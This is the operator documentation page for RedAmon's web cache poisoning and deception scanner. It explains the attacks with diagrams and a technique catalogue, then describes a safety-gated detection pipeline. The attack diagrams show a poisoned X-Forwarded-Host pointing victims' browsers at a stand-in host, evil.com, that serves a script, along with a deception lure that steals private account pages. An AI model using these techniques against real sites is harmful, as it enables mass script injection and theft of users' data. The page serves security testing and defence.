<!-- canonical-banner -->
> 📖 **Canonical version:** read this page on the official docs site — **[https://www.redamon.org/docs/web-cache-poisoning](https://www.redamon.org/docs/web-cache-poisoning)**. The GitHub wiki is a mirror.
<!-- canonical-banner -->

# Web Cache Poisoning

The Web Cache Poisoning (WCP) module is RedAmon's active scanner for **web cache poisoning** and **web cache deception**. Given the live URLs that earlier recon stages discovered, it finds URLs served through a cache and tests whether an attacker-controlled, *unkeyed* request component (a header, a query parameter, or a path trick) can be smuggled into a **shared cache entry** and then served to every other visitor.

It runs as **GROUP 6 Phase A** - in parallel with Nuclei, the GraphQL scanner, Subdomain Takeover, and VHost & SNI - because all of them consume the same inputs (`BaseURL`, `Endpoint`, `Technology`) and produce `Vulnerability` nodes, but have zero data dependency on each other. **Active and disabled by default.** Enable in the project settings under the **Web Cache Poisoning** tab.

> **Want the engineering-level reference?** This page is the operator-facing guide. The exhaustive internals (every file in the `recon/cache_scan` package, the WCVS report schema, the FP-guard logic, the scoring tiers) live in [`docs/readmes/README.WCP_RECON_MODULE.md`](https://github.com/samugit83/redamon/blob/master/docs/readmes/README.WCP_RECON_MODULE.md) in the project repo.

> **New to web cache attacks?** Read top to bottom. The first half teaches the attack itself, [how caches work](#how-web-caches-work-the-foundation) → [how poisoning works](#how-web-cache-poisoning-works-step-by-step) → [how deception works](#how-web-cache-deception-works-the-mirror-image) → [the full technique catalogue](#catalogue-of-techniques). The second half shows how RedAmon detects it, [the two engines](#why-a-dedicated-module-and-two-engines) and [the scan pipeline step by step](#how-a-scan-flows-the-macro-view). If you just want to run it, jump to the [UI parameter reference](#full-ui-parameter-reference).

---

## The core concept

A cache decides "have I seen this request before?" using a **cache key** built from *some* request components (the **keyed** ones - usually method + host + path + a few query params) while ignoring others (the **unkeyed** ones - most headers). If the backend *uses* an unkeyed component to shape the response, an attacker can poison the cached response for everyone:

1. The attacker sends a request with a malicious value in an unkeyed header (e.g. `X-Forwarded-Host: evil.example`).
2. The cache ignores that header for keying, so it treats the request as the normal page and **stores the poisoned response**.
3. Every subsequent innocent visitor who requests the same page is served the attacker's poisoned copy from cache - no attacker interaction required.

| Term | Meaning |
|------|---------|
| **Cache key** | The request components a cache uses to decide "same request?" |
| **Keyed / unkeyed** | Components included in / ignored by the cache key. Unkeyed + backend-trusted = the poisoning door |
| **Cache buster** | A unique value forcing a fresh cache entry, used to isolate every test from the real page |
| **Canary** | A benign, recognisable marker injected as the payload (non-resolving `.invalid` host) |
| **Poisoning vs deception** | Poisoning *pushes* a malicious response to all victims; deception *pulls* a victim's private response into a shared cache |
| **CPDoS** | Cache-poisoned denial of service (serving an error/oversized response to everyone). Off by default |
| **Cache oracle** | A reliable signal (here, header-based) of whether a response was a cache hit or miss |

---

## How web caches work (the foundation)

To understand the attack you first have to understand the thing being attacked. A **cache** is a layer that sits between the visitor and the web server (the "origin") and keeps copies of responses so it can answer repeat requests itself, without bothering the origin. Caches exist for speed and scale: a CDN edge node in the visitor's own city can return a page in 10 ms instead of 300 ms, and it shields the origin from millions of identical requests.

There are two families of cache, and the distinction is the whole game:

- **Private caches** store responses for **one** user (your browser cache, a per-user cache). Poisoning one only hurts that single user, so the impact is low.
- **Shared caches** store **one** copy of a response and hand it to **every** user who asks for the same thing. CDNs (Cloudflare, Fastly, Akamai), reverse proxies (Varnish, nginx, Apache Traffic Server), and ISP proxies are all shared caches. This is what web cache poisoning targets: poison the single shared copy and you have poisoned it for everyone at once.

### The cache key: how a cache decides "same request?"

When a request arrives, the shared cache computes a **cache key** by hashing together a chosen subset of the request, then looks that key up:

```
cache key  =  method + scheme + host + path + (a few specific query params)
```

If a stored response already exists under that key, the cache serves it (a **HIT**) and never contacts the origin. If not, it forwards to the origin (a **MISS**), stores the response it gets back, and serves it.

The detail that makes poisoning possible: **the cache key only includes some parts of the request.** Everything else is **unkeyed**, meaning the cache ignores it when matching. Most HTTP request headers (`X-Forwarded-Host`, `User-Agent`, often cookies) and frequently most query parameters are unkeyed by default.

- **Keyed** = part of the key = the cache treats a change here as a *different* page.
- **Unkeyed** = ignored by the key = two requests that differ *only* here collide on the **same** cached entry.

The `Vary` response header lets the origin tell the cache "also key on this request header" (for example `Vary: Accept-Encoding`). RedAmon's oracle captures `Vary` because it reveals which headers are *already* keyed, and therefore safe to ignore as attack vectors.

### Where the vulnerability actually lives

A cache is perfectly safe as long as **unkeyed inputs never change the response.** The bug appears only when two things are true at the same time:

1. The backend **reads an unkeyed input** and lets it shape the response (reflects it into the HTML, uses it to build a redirect `Location`, branches on it to pick a status code), **and**
2. The cache **stores that response** and later serves it to other people under a key the attacker can also reach.

When those two overlap, an attacker tweaks the unkeyed input, the origin bakes the attacker's value into the response, the cache files it under the normal key, and every later visitor is served the poisoned copy. That overlap, "unkeyed but backend-trusted", is the single door this entire module hunts for.

---

## How web cache poisoning works (step by step)

Poisoning **pushes** a malicious response into the shared cache so that it is served to all victims. The canonical attack chain:

```mermaid
%%{init: {'theme':'base','themeVariables':{'actorBkg':'#64748b','actorBorder':'#475569','actorTextColor':'#ffffff','actorLineColor':'#8b949e','signalColor':'#8b949e','signalTextColor':'#737b85','noteBkgColor':'#b45309','noteBorderColor':'#92400e','noteTextColor':'#ffffff','labelBoxBkgColor':'#475569','labelBoxBorderColor':'#8b949e','labelTextColor':'#ffffff','loopTextColor':'#737b85','activationBkgColor':'#475569','activationBorderColor':'#8b949e','sequenceNumberColor':'#ffffff','primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85'},'sequence':{'noteMargin':12,'boxMargin':12}}}%%
sequenceDiagram
    participant A as Attacker
    participant Cache as Shared cache / CDN
    participant O as Origin server
    participant V as Victim (any visitor)
    A->>Cache: GET /page  with  X-Forwarded-Host: evil.com
    Note over Cache: header is UNKEYED, key = GET + host + /page
    Cache->>O: MISS, forward request (header passes through)
    O-->>Cache: 200 page with #lt;script src="//evil.com/x.js"#gt;
    Note over Cache: stores poisoned body under the normal key
    V->>Cache: GET /page  (a totally normal request)
    Cache-->>V: HIT, poisoned page with the attacker's script
    Note over V: victim's browser loads //evil.com/x.js  →  mass stored XSS
```

1. **Find an unkeyed input the backend trusts.** Here the app reflects `X-Forwarded-Host` into an absolute `<script src>` URL, which is common when a framework builds canonical or asset URLs from the "host" the proxy reports rather than from a fixed config value.
2. **Send one poisoning request.** The attacker sets `X-Forwarded-Host: evil.com`. The cache does not key on that header, so as far as it is concerned this is just a normal request for `/page`.
3. **The origin bakes in the payload.** The generated response now points the script tag at `//evil.com/x.js`.
4. **The cache stores it under the normal key.** In a real attack there is no cache-buster, so it lands on the *real* `/page` entry.
5. **Every victim is poisoned.** Anyone who requests `/page` is served the cached, attacker-controlled markup and runs the attacker's JavaScript. One request, unlimited victims, no victim interaction, lasting until the entry expires.

**Why poisoning is so severe:** it is *mass* (one cached entry serves everyone), *zero-interaction* (the victim simply browses normally), and *persistent* (it lasts the cache TTL and can be re-poisoned on expiry). Depending on which unkeyed input the backend trusts, the very same mechanism yields stored XSS, open redirect, JavaScript/asset hijack, HTTPS-to-HTTP downgrade, or a site-wide denial of service.

---

## How web cache deception works (the mirror image)

Deception is the inverse trick. Instead of pushing a payload *out* to everyone, the attacker **pulls a victim's private response *into* the shared cache**, then reads it back from a URL the attacker controls.

The mechanism is **path confusion**: many caches will store anything whose path *looks* static (ends in `.css`, `.js`, `.jpg`) regardless of what the origin actually returned, while the origin ignores the extra path segment and serves the normal dynamic page.

```mermaid
%%{init: {'theme':'base','themeVariables':{'actorBkg':'#64748b','actorBorder':'#475569','actorTextColor':'#ffffff','actorLineColor':'#8b949e','signalColor':'#8b949e','signalTextColor':'#737b85','noteBkgColor':'#b45309','noteBorderColor':'#92400e','noteTextColor':'#ffffff','labelBoxBkgColor':'#475569','labelBoxBorderColor':'#8b949e','labelTextColor':'#ffffff','loopTextColor':'#737b85','activationBkgColor':'#475569','activationBorderColor':'#8b949e','sequenceNumberColor':'#ffffff','primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85'},'sequence':{'noteMargin':12,'boxMargin':12}}}%%
sequenceDiagram
    participant A as Attacker
    participant V as Victim (logged in)
    participant Cache as Shared cache / CDN
    participant O as Origin server
    A->>V: lure: click https://site/account/profile/fake.css
    V->>Cache: GET /account/profile/fake.css  (carries the victim's session cookie)
    Note over Cache: path ends in .css  →  cache decides "static, cacheable"
    Cache->>O: MISS, forward
    Note over O: origin ignores /fake.css, serves /account/profile
    O-->>Cache: 200 victim's private profile (name, email, tokens)
    Note over Cache: stores the PRIVATE page under /account/profile/fake.css
    A->>Cache: GET /account/profile/fake.css  (no cookie)
    Cache-->>A: HIT, the victim's private profile
```

1. The attacker lures a logged-in victim to `https://site/account/profile/fake.css`.
2. The victim's browser sends the request **with their session cookie** attached.
3. The cache sees the `.css` suffix and decides the response is a cacheable static file.
4. The origin ignores the bogus `/fake.css` (or maps it to the same controller) and returns the victim's **private** account page.
5. The cache stores that private page under the attacker-known URL.
6. The attacker requests the exact same URL **with no cookie at all** and is handed the victim's private data straight from cache.

**Poisoning vs deception in one line:** poisoning *pushes* attacker content **out** to all victims; deception *pulls* a victim's private content **in** for the attacker. WCVS gives broad deception coverage, and RedAmon now adds a native, **auth-aware** deception probe: when the project has a session in scope it plants the authenticated page at a static-suffix URL (`…/x.css`, `…;x.css`) and confirms that same private response is served **from cache to an anonymous request** before recording it.

---

## Catalogue of techniques

The attack surface is far wider than "one weird header." Below is the full landscape this module reasons about, grouped by mechanism. The **Engine** column shows what covers each one: **W** = WCVS breadth sweep, **N** = RedAmon native hypotheses + confirmation.

### 1. Unkeyed header poisoning
The classic family: a request header the cache ignores but the backend trusts and reflects or acts on.

| Technique | Example header(s) | Typical impact | Engine |
|-----------|-------------------|----------------|:--:|
| Host override | `X-Forwarded-Host`, `X-Host`, `X-Original-Host`, `X-Host-Override`, `Forwarded` | Reflected/stored XSS, open redirect, password-reset link poisoning | W + N |
| Routing / server | `X-Forwarded-Server`, `X-Forwarded-Host-Override`, `X-HTTP-Host-Override` | Same as host override | N |
| Scheme / protocol | `X-Forwarded-Proto`, `X-Forwarded-Scheme`, `X-Original-Scheme`, `X-Url-Scheme` | Forced HTTPS-to-HTTP downgrade, redirect loop, insecure asset load | W + N |
| Port | `X-Forwarded-Port` | Redirect to the wrong port, broken absolute URLs | N |
| URL / path override | `X-Original-URL`, `X-Rewrite-URL` | Cache-key vs routing confusion, serve the wrong page | N |
| Client IP | `X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`, `X-Client-IP` | Geo/ACL bypass cached for all, reflected-IP XSS | N |
| Custom / vendor | app-specific headers (`X-Country`, debug or CDN headers) | Whatever the app trusts | W |

### 2. Unkeyed parameter and cookie poisoning

| Technique | How it works | Impact | Engine |
|-----------|--------------|--------|:--:|
| Unkeyed query param | A parameter that changes the response but is excluded from the key (`utm_*`, `lang`, tracking params) | Reflected XSS / redirect cached for everyone | W |
| Fat GET | A request body sent on a GET; the cache keys on the URL only while the origin reads the body | Smuggle a payload past the cache key | W + N |
| Parameter cloaking | Duplicate or oddly-delimited params (`?x=1;x=2`) parsed differently by cache vs origin | Bypass the key, poison the entry | W |
| Cookie poisoning | An unkeyed cookie the backend reflects into the page | Reflected content cached across users | W |

### 3. Cache-key manipulation

| Technique | How it works | Impact | Engine |
|-----------|--------------|--------|:--:|
| Cache-key normalization | The cache normalizes path/params (case-folding, `%`-decoding, trailing slash, `;`-matrix params) differently than the origin | Two different requests collide on one key | W + N |
| Cache-key injection | Inject a delimiter so the attacker's variant maps onto the victim's key | Targeted poison of a specific entry | W |
| Path normalization | `/page/..%2f`, encoded slashes, dot-segments resolved differently by the two layers | Serve the wrong cached resource | W |

### 4. CPDoS (cache-poisoned denial of service) - research profile only

| Variant | Mechanism | Impact | Engine |
|---------|-----------|--------|:--:|
| HHO (HTTP Header Oversize) | Send a header larger than the origin accepts but the cache still forwards; the origin returns an error and the cache stores that error for everyone | Site-wide outage | W (gated) |
| HMC (HTTP Meta Character) | A meta or control character the cache forwards but the origin rejects | Cached error page | W (gated) |
| HMO (HTTP Method Override) | `X-HTTP-Method-Override` flips the method at the origin only | Cached 4xx/5xx for all visitors | W (gated) |

CPDoS is **off by default** and only runs in the `research` profile with the Allow-CPDoS toggle, because by design it serves errors to real users.

### 5. Web cache deception

| Variant | The trick | Impact | Engine |
|---------|-----------|--------|:--:|
| Static-extension confusion | `/account/profile/x.css` | Cache stores the private page | W + N |
| Path-parameter confusion | `/account/profile;x.css`, `/account/profile%2fx.css` | Same, but bypasses stricter caches | W + N |
| Encoded delimiter / newline | `%0a`, `%23`, `%3f` injected before the static suffix | Defeat suffix checks | W |
| Static-directory confusion | `/static/..%2faccount/profile` | Map a dynamic page under a cached directory | W |

### 6. Framework-specific (fingerprint-gated)
RedAmon adds these only when the recon technology fingerprint matches the stack, to keep request volume sane:

| Stack | Vector | What it abuses | Engine |
|-------|--------|----------------|:--:|
| Next.js | `x-invoke-status`, `__nextDataReq`, `x-now-route-matches`, `Rsc` | Forces an error render or data route that the cache then stores; CPDoS or data confusion | N |
| Nuxt | `/_payload.json` path confusion | Cache a payload route in place of the page | N |
| Remix / React Router | `_data` param, `Host`/`X-Forwarded-Host` port confusion | Serve a data response or a wrong-host build | N |

---

## Why a dedicated module (and two engines)

Detection is a **two-engine pipeline**. Each engine alone is insufficient: the first is broad but noisy, the second is precise but narrow. Together they turn "looks vulnerable" into a trustworthy, scored finding.

```mermaid
%%{init: {'theme':'base','themeVariables':{'primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85','edgeLabelBackground':'#475569','clusterBkg':'transparent','clusterBorder':'#8b949e','titleColor':'#737b85'},'flowchart':{'padding':14,'nodeSpacing':36,'rankSpacing':58}}}%%
flowchart LR
    T["Target URLs"] --> W["WCVS · breadth<br/>find suspects<br/>10+ technique classes"]
    W --> C["Native 5-phase · depth<br/>confirm suspects<br/>baseline → poison → clean"]
    C --> F["Scored findings<br/>≥ min confidence"]

    classDef step fill:#64748b,stroke:#475569,color:#ffffff
    classDef out fill:#b45309,stroke:#78350f,color:#ffffff
    class T,W,C step
    class F out
```

| Engine | Role | Strength | Weakness |
|--------|------|----------|----------|
| **WCVS** (Hackmanit Web Cache Vulnerability Scanner, Go) | **Breadth** - find suspects | 10+ technique classes, built-in crawler, deception coverage, mature | High-noise; a "vulnerable" verdict needs re-proof |
| **RedAmon native** (Python, Phases 1b–5) | **Depth** - confirm suspects | Precise, fingerprint-aware, integrated scoring/safety/graph; reflected **and** non-reflective (differential) detection | Single-shot poison (no concurrent race-winning) |

WCVS casts the wide net (the "find suspects" half); the native confirmation engine re-validates every suspect with a safe baseline → poison → clean → persistence sequence (the "prove it" half). Only findings that pass the confidence threshold become `Vulnerability` nodes.

---

## Pipeline position

```
GROUP 4  → HTTP probing (httpx)            → live BaseURLs
GROUP 5  → Resource enumeration            → parameterized Endpoints
GROUP 5b → JS Reconnaissance
GROUP 6 Phase A  → Nuclei  ||  GraphQL  ||  Subdomain Takeover  ||  VHost & SNI  ||  Web Cache Poisoning   ← parallel fan-out
GROUP 6 Phase B  → MITRE enrichment (consumes Nuclei CVEs)
```

WCP must run **late** because it depends on two products of earlier stages:

1. **Live URLs** - from `http_probe.by_url` (GROUP 4 httpx) and `resource_enum` (GROUP 5 crawling). You cannot test cache poisoning before you know which URLs are live.
2. **Technology fingerprint** - the framework hypothesis packs (Next.js, Nuxt, Remix) only fire when the recon fingerprint makes them plausible.

Phase A is fanned out via `ThreadPoolExecutor`. Every scanner is handed one deep copy of the shared `combined_result`, taken before the first one starts, and its `_isolated` wrapper copies it again, so no scanner reads the dict while finished answers are merged into it. WCP **reuses the exact same target builder Nuclei uses** (`build_target_urls`) - no duplicated discovery logic.

---

## How a scan flows (the macro view)

```mermaid
%%{init: {'theme':'base','themeVariables':{'primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85','edgeLabelBackground':'#475569','clusterBkg':'transparent','clusterBorder':'#8b949e','titleColor':'#737b85'},'flowchart':{'padding':14,'nodeSpacing':36,'rankSpacing':58}}}%%
flowchart TD
    S0["0 · Collect targets<br/>http_probe + resource_enum · RoE filtered · cap 200"]
    S1["1 · WCVS breadth<br/>docker run redamon-wcvs → candidates"]
    S1b["1b · Cache oracle<br/>X-Cache / Age / CF-Cache-Status / silent-cache"]
    S2["2 · Cache-buster<br/>isolated test slot"]
    S3["3 · Hypotheses<br/>WCVS + generic + framework packs"]
    S4["4 · Confirmation<br/>baseline → poison → clean → persisted?"]
    S5["5 · Scoring<br/>Confirmed / Strong / Tentative / Rejected"]
    S0 --> S1 --> S1b --> S2 --> S3 --> S4 --> S5
    S5 --> OUT["cache_scan output<br/>scan_metadata · by_target · findings · summary"]
    OUT --> NEO[("Neo4j<br/>Vulnerability source=cache_poisoning")]

    classDef step fill:#64748b,stroke:#475569,color:#ffffff
    classDef out fill:#b45309,stroke:#78350f,color:#ffffff
    classDef store fill:#0f766e,stroke:#134e4a,color:#ffffff
    class S0,S1,S1b,S2,S3,S4,S5 step
    class OUT out
    class NEO store
```

### Step 0 - Collect and gate targets
You cannot test caching on a URL you have not discovered, so the module starts by building its target list from what earlier recon already proved is live. Targets are unioned from three sources: (1) parameterized endpoint URLs from `resource_enum` (the crawlers, GROUP 5), because pages that take parameters are the ones most likely to reflect input; (2) live BaseURLs from `http_probe` (httpx, GROUP 4); and (3) a synthesised `http(s)://{hostname}` for any in-scope host that nothing else covered, so a host is never skipped just because it was not crawled.

The combined list is then deduplicated and **gated twice before any packet leaves**:

- **Rules of Engagement filtering** drops every excluded host *and any of its subdomains*, so an out-of-scope target can never be probed even if it slipped into the graph.
- A hard **cap of 200 URLs** keeps a huge attack surface from turning into a runaway active scan. WCVS sends hundreds of requests per URL, so 200 URLs is already tens of thousands of requests; the cap is a safety and time budget, not a discovery limit. The hosts of the URLs past the cap were not tested, so they keep their earlier cache-poisoning findings, and so does the host of a URL whose confirmation failed or that never answered the cache oracle (`no answer` in Coverage Limitations). A host whose TLS certificate the oracle refused (self-signed, expired or for another name, with `WEB_CACHE_POISON_VERIFY_SSL` on) did answer, so its gap reads `TLS certificate refused (WEB_CACHE_POISON_VERIFY_SSL on)` instead, and the log says `[!][CachePoison] N host(s) not fully tested (TLS certificate refused (WEB_CACHE_POISON_VERIFY_SSL on)): their earlier cache findings are kept`. Nothing on it was tested, so it keeps those findings too; turn Verify SSL off to test it.

This is also exactly the target builder Nuclei uses (`build_target_urls`), so the two scanners agree on scope and there is no second, drifting copy of the discovery logic.

### Phase 1 - WCVS breadth sweep ("find suspects")
WCVS (the Hackmanit Web Cache Vulnerability Scanner) is the wide net. Its job is *coverage*: for every target it runs its own mini-crawl and then throws its full library of technique classes (unkeyed headers, parameter tricks, path normalization, deception, and more) at each cacheable URL, looking for any sign that an unkeyed input changed a cached response. It is deliberately aggressive and high-recall, which is why its raw verdicts are treated as **suspects, not findings**, and handed to the native confirmer for re-proof.

Mechanically it runs **Docker-in-Docker**: the recon container shells out to the host Docker daemon to launch the `redamon-wcvs` image, exactly like Nuclei and Katana do. All targets go in as one batch (`-u file:/targets/targets.txt`), and WCVS writes its JSON report **incrementally after each URL**, so even if it times out partway through, RedAmon still parses every URL it finished. Each vulnerable check in that report becomes one **candidate** carrying the URL, the technique, and the specific vector to re-test. WCVS is launched with safety skips baked in (see [Safety model](#safety-model)) and with `-stime` to disable time-based cache detection, which infers caching from response-time deltas and is notoriously false-positive prone. The WCVS container is named `wcvs-<run id>-<8 hex>`, and on a timeout it is stopped by that name, so it never scans on after the run has moved on (`WCVS timed out after Ns — stopped it, parsing partial report` in the log). If WCVS fails for any reason (timeout, no report, malformed JSON) the phase keeps the candidates it parsed (none, without a report) and is **non-fatal**: the native hypotheses in Phase 3 still run, so the scan degrades gracefully instead of aborting. An unfinished WCVS run counts every target as not fully tested, so their hosts keep their earlier cache-poisoning findings at the end-of-run prune and the report's Coverage Limitations names the gap.

### Phase 1b - Cache oracle (is this URL even cached?)
This is the gate that makes the whole module both safe and meaningful. Web cache poisoning is, by definition, impossible on a URL that is not cached: if every request hits the origin fresh, there is no shared entry to poison. So before spending any poison requests, the oracle answers one question per URL, "is a shared cache actually storing this response?", and a *no* means the URL is dropped immediately. This both avoids wasting requests and prevents false positives where a one-off reflected value gets mistaken for a cached one.

The hard part is that caches do not announce themselves uniformly, so the oracle reads several independent signals. For each URL it issues up to three GETs (at least two, to catch a MISS that warms into a HIT, and caches that only store on a later request) and inspects the responses:

- **Status headers** carry a hit/miss token: `x-cache`, `cf-cache-status`, `x-cache-status`, `x-drupal-cache`, `x-varnish` (numeric - two ids = a hit), `x-served-by`/`x-cache-hits` (Fastly), `x-iinfo` (Imperva), `x-cache-lookup` (Squid), and more. Tokens map as: `hit` → cached; `miss`/`expired` → cacheable; `stale`/`updating` → served stale from cache; `dynamic`/`bypass`/`pass`/`no-cache` → cache present but **not caching this URL** (Cloudflare `dynamic` correctly does **not** count as cacheable).
- **Presence headers** (`via`, `surrogate-control`, `cdn-cache-control`, `x-cdn`) prove a cache layer exists.
- A positive **`age`** header means the response was served from cache.
- `cache-control: public` / a non-zero `max-age` marks the URL cache-eligible (unless `private`/`no-store`).
- `vary` is captured (which request headers are keyed) and surfaced downstream.
- **Behavioural fallback (silent caches):** when no cache header is present, the oracle probes twice across a short delay and flags a cache if the origin `Date` header is **frozen** and the body is identical (a cache replays the stored response with its original Date; a live origin advances it). This reads a server-generated header, so it is **not** the FP-prone response-time inference WCVS disables.

**A URL that isn't cacheable is skipped**, and the reason is recorded in `by_target` for visibility.

### Phase 2 - Cache-buster placement (the safety core)
This phase is what separates a *scanner* from an *attack*. A real attacker poisons the live entry on purpose, harming everyone who visits. A scanner must prove the exact same vulnerability **without** ever touching the entry real users hit. The cache buster is how.

A cache buster is a unique, single-use value (by default a query parameter named `rdmncb`, e.g. `?rdmncb=cb9f1a2b`) that the cache *does* key on. Because it is part of the key and never seen before, the cache treats the test request as a **brand-new entry** with its own private slot. The test sequence then poisons *that throwaway slot* and reads the poison back from *that throwaway slot*, proving the vulnerability, while the genuine `/page` entry (with no buster) is never written to and live visitors are never served anything the scanner produced.

`find_cache_buster` first confirms the chosen parameter actually participates in the cache key (adds it, requests twice, checks the responses diverge as expected). Crucially, **every single vector mints a fresh buster value**, so tests never collide with each other either. This is a hard safety control, not merely an optimisation, and it is why the scan can run against production caches in the `safe-confirm` profile.

### Phase 3 - Hypotheses (native test vectors)
A "hypothesis" is a concrete guess of the form "header X is unkeyed and the backend trusts it." Each one becomes a vector the confirmer will test. This phase exists for two reasons: to **re-test every WCVS suspect** faithfully (mapping each WCVS candidate to the right vector type so a parameter or deception finding is not forced through the header path), and to **add coverage WCVS may have missed**, especially modern framework-specific tricks. A vector that WCVS already tested is not duplicated.

Each hypothesis carries three pieces of metadata that tell Phase 4 how to inject it and what to look for: `vector_type` (`header` | `param` | `path`), `payload_kind` (`host` | `value` | `path` | `scheme` | `port` | `ip`), and an `impact_hint`. The `payload_kind` is what decides whether the vector is detected by **reflection** or by **behaviour change**, which matters because not every poison echoes a visible marker (more on that in Phase 4).

There are two sources of vectors:

1. **Generic unkeyed headers** (always tried unless WCVS already covered them), organised into families:
   - **host spoof** → `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server`, `X-Original-Host`, `X-Host-Override`, `Forwarded`, …
   - **scheme/proto** → `X-Forwarded-Proto`, `X-Forwarded-Scheme`, `X-Original-Scheme`, `X-Url-Scheme`
   - **port** → `X-Forwarded-Port`
   - **URL override** → `X-Original-URL`, `X-Rewrite-URL`
   - **client-IP** → `X-Forwarded-For`, `X-Real-IP`, `True-Client-IP`, `X-Client-IP`

   Host/path/value headers carry the benign `.invalid` canary (reflective); scheme/port/IP headers carry a fixed benign value (`https` / `443` / `127.0.0.1`) because they poison via *behaviour change*, not by echoing a marker - these are caught by the differential detector in Phase 4.
2. **Framework packs**, gated on the recon technology fingerprint and the Framework-packs toggle:
   - **Next.js** → `x-invoke-status` (CPDoS via `/_error` render), `__nextDataReq`, `x-now-route-matches`, `Rsc`
   - **Nuxt** → `/_payload.json` path confusion
   - **Remix / React Router** → `_data`, `Host`/`X-Forwarded-Host` port confusion

### Phase 4 - Behavioural confirmation (the heart of the engine)
For each vector, the confirmer runs a 4-request sequence **all in one isolated cache-buster slot**, using a **benign canary**:

```mermaid
%%{init: {'theme':'base','themeVariables':{'actorBkg':'#64748b','actorBorder':'#475569','actorTextColor':'#ffffff','actorLineColor':'#8b949e','signalColor':'#8b949e','signalTextColor':'#737b85','noteBkgColor':'#b45309','noteBorderColor':'#92400e','noteTextColor':'#ffffff','labelBoxBkgColor':'#475569','labelBoxBorderColor':'#8b949e','labelTextColor':'#ffffff','loopTextColor':'#737b85','activationBkgColor':'#475569','activationBorderColor':'#8b949e','sequenceNumberColor':'#ffffff','primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85'},'sequence':{'noteMargin':12,'boxMargin':12}}}%%
sequenceDiagram
    participant S as Scanner
    participant C as Cache / CDN
    participant B as Backend
    Note over S,C: every request carries the same unique cache-buster (isolated slot)
    S->>C: 1 · baseline GET busted_url (clean)
    C->>B: miss → fetch
    B-->>C: clean response
    C-->>S: baseline (record baseline_hash)
    S->>C: 2 · poison GET busted_url + canary payload
    C->>B: unkeyed input ignored by cache key → fetch
    B-->>C: response reflecting canary
    C-->>S: poisoned (reflected_in_baseline?)
    Note over C: cache stores poisoned body under the busted_url key
    S->>C: 3 · clean GET busted_url (NO payload)
    C-->>S: HIT → poisoned body (persisted_on_clean? cache_hit_on_clean?)
    S->>C: 4 · repeat clean GET (stability)
    C-->>S: HIT → canary again (repeated_ok, stable)
```

> **The decisive moment is step 3:** ask again as an innocent user, with no payload, and see the poison come back from cache. That is poisoning, proven.

**Two detection modes run together:**

- **Reflected** - the benign canary marker is echoed in the body or a redirect `Location`. Unambiguous proof; the only mode allowed to reach the `Confirmed` tier.
- **Differential (non-reflective)** - the poison changes the response *behaviour* (a `Location` redirect, a **status code** flip, or the **body**) with no echoed marker. Catches the class reflection-only confirmers are blind to: CPDoS status flips, redirect/scheme poisoning, cache-key confusion serving a different body. Capped at `Strong` (never `Confirmed`), since a behavioural diff is inherently more coincidence-prone than a reflected marker.

**False-positive guard.** Differential mode issues **two** clean baselines first and only trusts the response dimensions that were *identical* across both. A page whose body flaps every request (timestamps, CSRF tokens) has its `body` dimension marked untrusted, so it cannot raise a body-diff finding - `status`/`location` can still be judged if they were stable.

### Phase 5 - Confidence scoring
Not every "yes" from Phase 4 is equally trustworthy, so instead of a raw true/false the engine assigns a **confidence tier** based on *how much* of the proof chain held. The single most important fact is `persisted_on_clean`: did the poison come back on the clean, payload-free follow-up request? If not, then whatever you saw was a one-request reflection, not a cached poison, and it is **Rejected** outright. If it did persist, the tier then rises with corroborating evidence, an observed cache HIT on the clean request, the poison repeating on a second clean request, and the response staying stable, each of which makes a coincidence less likely.

```mermaid
%%{init: {'theme':'base','themeVariables':{'primaryColor':'#64748b','primaryTextColor':'#ffffff','primaryBorderColor':'#475569','lineColor':'#8b949e','textColor':'#737b85','edgeLabelBackground':'#475569','clusterBkg':'transparent','clusterBorder':'#8b949e','titleColor':'#737b85'},'flowchart':{'padding':14,'nodeSpacing':36,'rankSpacing':58}}}%%
flowchart TD
    R["confirmation record"] --> P{"persisted_on_clean?"}
    P -- "&nbsp;no · reflected only&nbsp;" --> RJ["Rejected < 0.50"]
    P -- "&nbsp;yes&nbsp;" --> CH{"cache_hit AND repeated AND stable?"}
    CH -- "&nbsp;yes&nbsp;" --> CF["Confirmed 0.95–0.99"]
    CH -- "&nbsp;no&nbsp;" --> ST{"cache_hit or stable?"}
    ST -- "&nbsp;yes&nbsp;" --> SG["Strong 0.80–0.94"]
    ST -- "&nbsp;no&nbsp;" --> TT["Tentative 0.50–0.79"]

    classDef step fill:#64748b,stroke:#475569,color:#ffffff
    classDef good fill:#15803d,stroke:#14532d,color:#ffffff
    classDef strong fill:#0f766e,stroke:#134e4a,color:#ffffff
    classDef warn fill:#b45309,stroke:#78350f,color:#ffffff
    classDef guard fill:#b91c1c,stroke:#7f1d1d,color:#ffffff
    class R,P,CH,ST step
    class CF good
    class SG strong
    class TT warn
    class RJ guard
```

Only findings with `confidence ≥ Min confidence` (default 0.8, which keeps **Confirmed + Strong** and discards Tentative + Rejected) are written to the graph. Raising the threshold trades recall for precision; lowering it surfaces weaker signals you would then triage by hand. Separately, the concrete **impact** (resolved in Phase 4, for example a persisted payload landing in a `Location` header makes it `open_redirect`) maps to a severity and CVSS score: `stored_xss` → critical / 9.3, `open_redirect` → high / 7.4, `deception` → high / 7.5, `dos` → high / 7.5, `reflected` → medium / 5.3. Confidence (how sure we are it is real) and severity (how bad it is if real) are deliberately kept as two independent axes.

---

## Worked example (one Confirmed finding)

Target `https://shop.example/home`, Cloudflare-fronted, backend reflects `X-Forwarded-Host` into a `<script src>`. Buster `?rdmncb=cb9f1a2b`, canary `rdmn1a2b3c.redamon-poc.invalid`.

```mermaid
